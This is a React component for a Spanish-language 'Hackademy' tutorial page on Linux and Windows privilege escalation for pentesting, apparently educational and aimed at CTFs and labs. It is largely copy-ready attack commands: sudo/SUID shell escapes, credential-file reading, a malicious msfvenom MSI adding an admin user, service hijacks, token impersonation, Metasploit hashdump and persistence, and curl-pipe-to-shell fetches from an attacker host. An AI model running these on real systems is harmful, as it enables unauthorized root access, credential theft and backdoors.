// frontend/src/components/Hackademy/pages/Privilege.jsx
import React, { useState } from 'react';
import './pages.css';

const Privilege = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Explotación &gt; Privilege Escalation
        </div>
        <h1 className="tutorial-title">Privilege Escalation</h1>
        <p className="tutorial-subtitle">
          Técnicas de escalada de privilegios en Linux y Windows para pentesting
        </p>
        <div className="tutorial-meta">
          <span>🕒 22 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Explotación, Linux, Windows, Pentesting</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA:</strong> Solo prueba técnicas de escalada de privilegios en 
          sistemas que tengas permiso explícito para testear (CTFs, laboratorios propios).
        </div>

        <h2>¿Qué es Privilege Escalation?</h2>
        <p>
          Es el proceso de obtener mayores privilegios en un sistema del que inicialmente 
          se disponía. Puede ser <strong>horizontal</strong> (acceso a otro usuario del mismo nivel) 
          o <strong>vertical</strong> (acceso a usuario con más privilegios, como root/Administrator).
        </p>

        <h2>Tipos de Privilege Escalation</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Tipo</th>
                <th>Descripción</th>
                <th>Ejemplo</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Horizontal</strong></td>
                <td>Acceder a otro usuario con mismos privilegios</td>
                <td>user1 → user2</td>
              </tr>
              <tr>
                <td><strong>Vertical/Local</strong></td>
                <td>Usuario normal → superusuario</td>
                <td>user → root</td>
              </tr>
              <tr>
                <td><strong>Kernel</strong></td>
                <td>Explotar vulnerabilidades del kernel</td>
                <td>DirtyCow, DirtyPipe</td>
              </tr>
              <tr>
                <td><strong>SUID/SGID</strong></td>
                <td>Explotar binarios con privilegios elevados</td>
                <td>find, vim, nmap</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Reconocimiento Inicial</h2>

        <h3>Comandos básicos de reconocimiento</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos esenciales Linux</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('whoami\nid\nuname -a\ncat /etc/passwd\nps aux\nsudo -l', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Información del usuario
whoami          # Usuario actual
id              # ID y grupos
groups          # Grupos del usuario

# Información del sistema
uname -a        # Kernel version
cat /etc/os-release  # Distribución
hostname        # Nombre del host

# Usuarios y privilegios
cat /etc/passwd # Lista de usuarios
sudo -l         # Comandos permitidos con sudo
cat /etc/sudoers    # Configuración sudo

# Procesos y servicios
ps aux          # Todos los procesos
netstat -tulpn  # Puertos abiertos
systemctl list-units --type=service

# Archivos interesantes
find / -perm -4000 -type f 2>/dev/null  # SUID
find / -perm -2000 -type f 2>/dev/null  # SGID
find / -type f -name "*.log" 2>/dev/null # Logs
find / -type f -name "*backup*" 2>/dev/null`}
          </code></pre>
        </div>

        <h3>Comandos Windows</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos esenciales Windows</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('whoami /all\nsysteminfo\nnet user\nnet localgroup administrators', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Información de usuario
whoami          # Usuario actual
whoami /all     # Todos los privilegios
whoami /groups  # Grupos del usuario

# Información del sistema
systeminfo      # Información detallada
hostname        # Nombre del equipo
ver             # Versión de Windows

# Usuarios y grupos
net user        # Todos los usuarios
net user [username]  # Info específica
net localgroup administrators  # Administradores
net localgroup "Remote Desktop Users"

# Configuraciones
sc query        # Servicios
tasklist        # Procesos
schtasks /query /fo LIST  # Tareas programadas
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run  # Auto-run`}
          </code></pre>
        </div>

        <h2>Escalada Linux - Técnicas Comunes</h2>

        <h3>1. SUID Binaries</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Encontrar y explotar binarios SUID</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('find / -perm -4000 -type f 2>/dev/null', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Buscar binarios SUID
find / -perm -4000 -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \\;

# Binarios SUID comunes explotables:
# - find
# - vim/vi
# - nmap (modo interactivo)
# - bash (version antigua)
# - more/less
# - cp/mv
# - awk

# Ejemplo con find:
find . -exec /bin/sh \\; -quit
# O
find / -name test -exec whoami \\;

# Ejemplo con vim:
sudo vim -c ':!/bin/sh'

# Nmap modo interactivo (si SUID):
nmap --interactive
nmap> !sh`}
          </code></pre>
        </div>

        <h3>2. Sudo sin contraseña</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos permitidos con sudo</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('sudo -l\n# Si puede ejecutar alguno:\nsudo /bin/bash\nsudo vi\nsudo find / -exec /bin/sh \\;', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Ver qué puede ejecutar con sudo
sudo -l

# Si muestra: (ALL) NOPASSWD: ALL
sudo /bin/bash  # ¡Root inmediato!

# Si permite comandos específicos:
# Python:
sudo python -c 'import os; os.system("/bin/bash")'

# Find:
sudo find / -exec /bin/sh \\;

# Vi/Vim:
sudo vim -c ':!/bin/sh'

# Less/More:
sudo less /etc/passwd
# Luego: !/bin/bash

# Man:
sudo man man
# Luego: !/bin/bash

# Awk:
sudo awk 'BEGIN {system("/bin/bash")}'

# Tar:
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash`}
          </code></pre>
        </div>

        <h3>3. Archivos de Configuración</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Archivos con credenciales</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('find / -name "*.php" -type f 2>/dev/null | xargs grep -l "password"\ncat /etc/shadow 2>/dev/null', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Archivos con passwords:
find / -name "*.txt" -o -name "*.conf" -o -name "*.cfg" -o -name "*.ini" 2>/dev/null
find / -type f -exec grep -l "password" {} \\; 2>/dev/null

# Archivos comunes:
/etc/shadow          # Hashes de contraseñas (necesita root)
/etc/passwd          # Información de usuarios
~/.bash_history      # Historial de comandos
~/.ssh/              # Claves SSH
/var/log/            # Logs (pueden contener credenciales)

# Archivos de aplicación:
/var/www/html/config.php
/var/www/html/wp-config.php  # WordPress
/home/*/.mysql_history
/home/*/.psql_history

# Cron jobs:
crontab -l
ls -la /etc/cron*
cat /etc/crontab`}
          </code></pre>
        </div>

        <h3>4. Kernel Exploits</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Encontrar y usar exploits de kernel</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('uname -a\nsearchsploit linux kernel 3.13', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar versión del kernel
uname -a
cat /proc/version

# 2. Buscar exploits
# Localmente:
searchsploit linux kernel 3.13
searchsploit ubuntu 16.04

# Online buscar: "linux kernel [version] exploit"

# 3. Exploits comunes:
# DirtyCow (CVE-2016-5195) - Linux 2.6.22 - 4.8.3
# DirtyPipe (CVE-2022-0847) - Linux 5.8 - 5.16.11
# OverlayFS (CVE-2021-3493) - Ubuntu
# PwnKit (CVE-2021-4034) - Polkit

# 4. Compilar y ejecutar
# Transferir exploit a la máquina víctima
gcc exploit.c -o exploit
chmod +x exploit
./exploit

# 5. Usar herramientas automáticas:
# Linux Exploit Suggester 2
# LinPEAS (Linux Privilege Escalation Awesome Script)`}
          </code></pre>
        </div>

        <h2>Escalada Windows - Técnicas Comunes</h2>

        <h3>1. Servicios vulnerables</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Servicios con permisos débiles</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('sc qc [servicename]\nicacls "C:\\Path\\to\\service.exe"\naccesschk.exe -uvqc [servicename]', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Listar servicios
sc query
wmic service get name,displayname,pathname,startmode

# 2. Ver permisos de servicios
# Con accesschk.exe (SysInternals):
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv %USERNAME% *

# 3. Si tenemos permisos de modificación:
sc config [servicename] binpath="C:\\Windows\\System32\\cmd.exe"
sc stop [servicename]
sc start [servicename]

# O modificar directamente el ejecutable:
# Si tenemos write permissions en el .exe del servicio

# 4. Servicios comunes vulnerables:
# - Servicios que ejecutan como SYSTEM
# - Path no citado: C:\\Program Files\\Vuln Service\\service.exe
#   Se puede crear C:\\Program.exe para ejecutar como SYSTEM

# Ejemplo con path no citado:
sc config VulnService binPath="C:\\temp\\evil.exe"
net stop VulnService
net start VulnService  # Ejecuta evil.exe como SYSTEM`}
          </code></pre>
        </div>

        <h3>2. AlwaysInstallElevated</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Registros AlwaysInstallElevated</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\nreg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Verificar si está habilitado
reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated

# Si ambos devuelven 0x1, podemos instalar MSI como SYSTEM

# 2. Crear MSI malicioso
msfvenom -p windows/adduser USER=hacker PASS=Hacker123! -f msi -o evil.msi

# 3. Ejecutar instalación
msiexec /quiet /qn /i evil.msi

# Alternativa con msfconsole:
use exploit/windows/local/always_install_elevated
set session [session_id]
exploit

# 4. Verificar usuario creado
net user hacker`}
          </code></pre>
        </div>

        <h3>3. Token Impersonation</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Impersonación de tokens</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('incognito.exe list_tokens -u\nincognito.exe execute -c "NT AUTHORITY\\SYSTEM" cmd.exe', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Ver tokens disponibles
# Usando incognito (Metasploit):
meterpreter > load incognito
meterpreter > list_tokens -u

# 2. Si hay tokens de SYSTEM o Administrador
meterpreter > impersonate_token "NT AUTHORITY\\SYSTEM"
# O
meterpreter > impersonate_token "DOMAIN\\Administrator"

# 3. Ejecutar cmd como ese usuario
meterpreter > execute -f cmd.exe -i -t

# 4. En PowerShell:
# Listar procesos como otro usuario:
Get-Process -IncludeUserName | Where-Object {$_.UserName -match "SYSTEM"}

# 5. Juicy Potato / Rotten Potato
# Para servicios que ejecutan como SERVICE pero tienen SeImpersonatePrivilege
# Descargar JuicyPotato.exe
JuicyPotato.exe -l 1337 -p C:\\Windows\\System32\\cmd.exe -a "/c whoami" -t *

# 6. PrintSpoofer (más moderno)
# Para Windows 10/Server 2019
PrintSpoofer.exe -i -c cmd`}
          </code></pre>
        </div>

        <h2>Herramientas Automáticas</h2>

        <h3>Linux - LinPEAS</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Usar LinPEAS para enumeración</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Descargar y ejecutar
# Método 1: Descargar y ejecutar
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# Método 2: Piped execution
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Método 3: Con python servidor local
# En atacante:
python3 -m http.server 8000
# En víctima:
curl 192.168.1.50:8000/linpeas.sh | sh

# 2. Opciones útiles
./linpeas.sh -a  # Todas las checks (más lento)
./linpeas.sh -s  # Sólo stealth (más rápido)
./linpeas.sh -P  # Pasar credenciales para pruebas de sudo

# 3. Analizar output
# Buscar en rojo/amarillo: vectores de escalada
# SUID/SGID binaries
# Sudo permissions
# Cron jobs
# Writable files
# Kernel exploits sugeridos

# Otras herramientas:
# - Linux Exploit Suggester 2
# - LinEnum
# - LES (Linux Privilege Escalation Checker)`}
          </code></pre>
        </div>

        <h3>Windows - WinPEAS</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Usar WinPEAS para enumeración</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('.\\winpeas.exe\n.\winpeas.exe quiet cmd fast', 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Transferir WinPEAS a la víctima
# Método 1: Python server
# Atacante:
python3 -m http.server 8000
# Víctima (PowerShell):
Invoke-WebRequest -Uri "http://192.168.1.50:8000/winpeas.exe" -OutFile "winpeas.exe"

# Método 2: Certutil
certutil -urlcache -f http://192.168.1.50:8000/winpeas.exe winpeas.exe

# 2. Ejecutar WinPEAS
winpeas.exe
# O con opciones:
winpeas.exe quiet  # Modo silencioso
winpeas.exe cmd    # Salida para cmd
winpeas.exe notcolor  # Sin colores
winpeas.exe systeminfo userinfo procinfo  # Checks específicos

# 3. Analizar resultados
# Buscar:
# - AlwaysInstallElevated registry keys
# - Unquoted service paths
# - Writable services
# - Autologon credentials
# - Saved passwords
# - Vulnerable drivers

# Otras herramientas Windows:
# - PowerSploit (PowerUp.ps1)
# - Seatbelt
# - Windows Exploit Suggester
# - JAWS (Just Another Windows (Enum) Script)`}
          </code></pre>
        </div>

        <h2>Metasploit para Privilege Escalation</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Módulos de Metasploit para escalada</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('use post/multi/recon/local_exploit_suggester\nuse exploit/windows/local/bypassuac\nuse exploit/windows/local/ms16_032_secondary_logon_handle_privesc', 'code12')}
            >
              {copied === 'code12' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Sugeridor automático
use post/multi/recon/local_exploit_suggester
set session 1
run

# 2. Escalada Windows común
# Bypass UAC (User Account Control):
use exploit/windows/local/bypassuac
set session 1
run

# MS16-032 (Secondary Logon):
use exploit/windows/local/ms16_032_secondary_logon_handle_privesc
set session 1
run

# MS14-058 (TrackPopupMenu):
use exploit/windows/local/ms14_058_track_popup_menu
set session 1
run

# 3. Escalada Linux
# DirtyCow:
use exploit/linux/local/dirtycow
set session 1
run

# Sudo (si tiene NOPASSWD):
use exploit/linux/local/sudo_baron_samedit  # CVE-2021-3156
set session 1
run

# 4. Post-explotación después de escalada
# Dump hashes:
use post/windows/gather/hashdump
set session 1
run

# Persistencia:
use post/windows/manage/persistence_exe
set session 1
set REXEPATH /tmp/backdoor.exe
run`}
          </code></pre>
        </div>

        <h2>Checklist de Escalada</h2>

        <div className="tip-box">
          <strong>✅ Checklist Linux:</strong>
          <ul>
            <li>sudo -l (¿qué puede ejecutar sin password?)</li>
            <li>SUID/SGID binaries (find / -perm -4000)</li>
            <li>Cron jobs (crontab -l, /etc/cron*)</li>
            <li>Archivos de configuración con credenciales</li>
            <li>Kernel exploits (uname -a)</li>
            <li>Servicios ejecutando como root</li>
            <li>Capabilities (getcap -r / 2&gt;/dev/null)</li>
          </ul>
        </div>

        <div className="tip-box">
          <strong>✅ Checklist Windows:</strong>
          <ul>
            <li>whoami /all (privilegios y grupos)</li>
            <li>AlwaysInstallElevated registry keys</li>
            <li>Servicios con paths no citados</li>
            <li>Permisos débiles en servicios</li>
            <li>Tareas programadas</li>
            <li>Auto-run registry keys</li>
            <li>Saved credentials (cmdkey /list)</li>
          </ul>
        </div>

        <h2>Laboratorios de Práctica</h2>
        <ul>
          <li>TryHackMe: "Linux PrivEsc", "Windows PrivEsc" rooms</li>
          <li>HackTheBox: Máquinas fáciles como "Nibbles", "Lame"</li>
          <li>VulnHub: "Kioptrix" series, "Mr. Robot"</li>
          <li>Metasploitable 2/3: Máquinas vulnerables</li>
          <li>OverTheWire: "Bandit" wargame (Linux)</li>
        </ul>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/metasploit" className="nav-button prev">
          ← Metasploit Framework
        </a>
        <a href="/hackademy/aes-encryption" className="nav-button next">
          AES Encryption →
        </a>
      </footer>
    </div>
  );
};

export default Privilege;